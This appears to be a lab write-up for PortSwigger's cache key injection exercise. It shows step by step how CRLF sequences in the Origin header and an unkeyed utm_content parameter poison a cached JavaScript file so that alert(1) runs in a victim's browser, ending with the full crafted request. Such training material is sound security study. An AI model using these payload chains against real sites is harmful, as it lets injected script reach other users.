---
title: "Injection Into the Cache Key | PortSwigger"
description: >-
  Injection Into the Cache Key notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: face-woozy
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Injection Into the Cache Key

### Cache Key Injection

{% embed URL="https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection" %}

### Injection Into the Cache Key

We need to combine multiple faults (including **cache key injection**) to execute **`alert(1)`** in the victim's browser. The lab requires the use of the header **`Pragma: x-get-cache-key`**.

<figure><img src="../../.gitbook/assets/{BB8AEC0B-2845-4707-92E0-E0EC29FFBE3A}.png" alt=""><figcaption></figcaption></figure>

#### Reconnaissance

1/) Login behavior

* We have a connection panel.
* After login, we are redirected to **`/login/?lang=en`**.
* A session cookie is then set.

<figure><img src="../../.gitbook/assets/{CFDA343D-18D9-4A4E-B201-AD2D2F448C34}.png" alt=""><figcaption></figcaption></figure>

2/) Reflection of the `lang` parameter

* Our entry appears in the answer via `lang`:
* Example: **`/login/?lang=HELLLOOOO`**

```bash
/login/?lang=HELLLOOOO
```

<figure><img src="../../.gitbook/assets/{17906ACC-07FB-404C-A3F6-42BF0D0407C6}.png" alt=""><figcaption></figcaption></figure>

If we put HTML tags (e.g. `<h1>`), **it doesn't run**: there is HTML encoding**.

<figure><img src="../../.gitbook/assets/{475BC26C-7E37-43FF-99FE-E6EA7448F512}.png" alt=""><figcaption></figcaption></figure>

#### Operational Point of Entry

Hidden JS file: `localize.js`

```bash
/js/localize.js?lang=en&cors=0
```

We notice a script in the background:

* **`/js/localize.js?lang=en&CORS=0`**
* Answer observed:
* `document.cookie = 'lang=en';`

If we change `lang`, the value is reflected:

* **`/js/localize.js?lang=hello&CORS=0`** → `hello` appears in the answer.

<figure><img src="../../.gitbook/assets/{7FB44CFC-718B-41C9-8590-00A0B2841462}.png" alt=""><figcaption></figcaption></figure>

### Observation of the Cache Key

We add:

```http
Pragma: x-get-cache-key
```

And we get the key:

* `X-Cache-Key: /js/localize.js?lang=en&CORS=0$$`

<figure><img src="../../.gitbook/assets/{3354A351-D591-4D44-A0AB-4E95DDDAF7FA}.png" alt=""><figcaption></figcaption></figure>

We find that `CORS` influences the key, and that when playing **Origin** + `CORS`, we can make vary what enters the cache.

<figure><img src="../../.gitbook/assets/{6FB2F228-2C46-4DA5-81D4-9D3AF46409A0}.png" alt=""><figcaption></figcaption></figure>

### Injection of Headers via Back Cart

We use CRLF injection:

* `%0d%0a`

```
man ascii
```

<figure><img src="../../.gitbook/assets/image (3098).png" alt=""><figcaption></figcaption></figure>

#### 1) Test: Cookie Injection

We send:

* `Origin: hello%0d%0aSet-Cookie:%20csrfKey=a`

Result: the cookie is well interpreted on the answer side.

<figure><img src="../../.gitbook/assets/{51717951-1BA3-466A-849A-AE795F6B5783}.png" alt=""><figcaption></figcaption></figure>

#### JavaScript Injection by Manipulating `Content-Length`

We then try to inject content into the response with:

* `Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$$$`

In the answer, we find **`alert(1)`**.

<figure><img src="../../.gitbook/assets/{66177E98-484A-472A-B58B-FADF52A67773}.png" alt=""><figcaption></figcaption></figure>

#### Build Targeted Hidden Response

For the server to store this version (with `alert(1)`), the **cache key** must match a form that includes our injected `Origin`, for example:

{% code overflow="wrap" %}
```http
X-Cache-Key: /js/localize.js?lang=hello&cors=1$$origin=hello%0d%0aContent-Length: 8%0d%0a%0d%0aalert(1)
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{CE27C2CE-0BCC-4773-80C4-D26191AFA5A1}.png" alt=""><figcaption></figcaption></figure>

#### Offset on the Victim Side via an Ignored Parameter

We look for a parameter ignored by the cache (found with Param Miner):

* **`utm_content`**

We re-use the key cache and place the payload in `utm_content` to serve the poisoned resource while visiting `lang=en`.

Final Request (as we used):

{% code overflow="wrap" %}
```bash
GET /login?lang=en?utm_content=x%26cors=1%26x=1$$origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23 HTTP/2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{8B884C36-3E90-4DDF-8249-3CA7DAAFB044}.png" alt=""><figcaption></figcaption></figure>

When the victim opens the page in **`/login/?lang=en`** (via redirection), the poisoned content is served from the cache, and **`alert(1)`** runs.

<figure><img src="../../.gitbook/assets/{C2D5999F-6555-4179-B883-EC42FECE47B3}.png" alt=""><figcaption></figcaption></figure>
